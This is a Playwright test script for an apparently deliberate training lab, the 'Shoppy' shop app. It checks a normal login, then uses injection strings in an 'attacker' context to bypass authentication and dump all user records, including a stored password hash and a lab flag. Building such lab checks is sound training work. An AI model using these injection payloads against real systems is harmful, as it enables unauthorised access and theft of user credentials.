const assert = require('node:assert/strict');
const fs = require('node:fs');
const { chromium } = require('playwright');

const baseUrl = (process.env.SHOPPY_URL || 'http://127.0.0.1:18080').replace(/\/$/, '');
const expectedFlag = JSON.parse(fs.readFileSync('labs/shoppy/flags/manifest.json', 'utf8')).flags[0].value;

async function downloadJson(page) {
  const downloadPromise = page.waitForEvent('download');
  await page.getByRole('link', { name: 'Download export' }).click();
  const download = await downloadPromise;
  const path = await download.path();
  assert.ok(path, 'browser did not produce an export download');
  return JSON.parse(fs.readFileSync(path, 'utf8'));
}

async function login(page, username, password) {
  await page.goto(baseUrl + '/login');
  await page.getByLabel('Username').fill(username);
  await page.getByLabel('Password').fill(password);
  await page.getByRole('button', { name: 'Log In' }).click();
  await page.waitForURL('**/admin');
  await page.getByRole('heading', { name: 'Products of Shoppy App' }).waitFor();
}

(async () => {
  const browser = await chromium.launch({ headless: true });
  try {
    const normalContext = await browser.newContext({ acceptDownloads: true });
    const normalPage = await normalContext.newPage();
    await normalPage.goto(baseUrl + '/');
    assert.equal(await normalPage.title(), 'Shoppy Wait Page');
    await normalPage.getByText('Shoppy beta coming soon ! Stay tuned for beta access !').first().waitFor();
    assert.equal(await normalPage.locator('form').count(), 0, 'public wait page should not contain invented subscription form');

    await login(normalPage, 'josh', 'remembermethisway');
    for (const product of ['PC', 'Smartphone', 'Backpack', 'Jacket', 'Ventilator', 'Controller']) {
      await normalPage.getByRole('cell', { name: product }).waitFor();
    }
    await normalPage.getByRole('link', { name: 'Search for users' }).click();
    await normalPage.getByLabel('Username').fill('admin');
    await normalPage.getByRole('button', { name: 'Search' }).click();
    await normalPage.getByRole('link', { name: 'Download export' }).waitFor();
    const adminRecords = await downloadJson(normalPage);
    assert.equal(adminRecords.length, 1);
    assert.equal(adminRecords[0].username, 'admin');
    assert.equal(adminRecords[0].password, '23c6877d9e2b564ef8b32c3a23de27b2');
    await normalContext.close();

    const attackerContext = await browser.newContext({ acceptDownloads: true });
    const attackerPage = await attackerContext.newPage();
    await login(attackerPage, "admin' || 'a'=='a", 'invalid-password');
    await attackerPage.getByRole('link', { name: 'Search for users' }).click();
    await attackerPage.getByLabel('Username').fill("' || '1'=='1");
    await attackerPage.getByRole('button', { name: 'Search' }).click();
    await attackerPage.getByRole('link', { name: 'Download export' }).waitFor();
    const allRecords = await downloadJson(attackerPage);
    assert.equal(allRecords.length, 2);
    const josh = allRecords.find((record) => record.username === 'josh');
    assert.ok(josh, 'josh record missing from injected search');
    assert.ok(josh.notes.includes(expectedFlag), 'exact TTP Flag missing from exported user record');
    await attackerContext.close();

    process.stdout.write('ALL_SHOPPY_BROWSER_TESTS_PASSED\n');
  } finally {
    await browser.close();
  }
})().catch((error) => {
  console.error(error);
  process.exit(1);
});
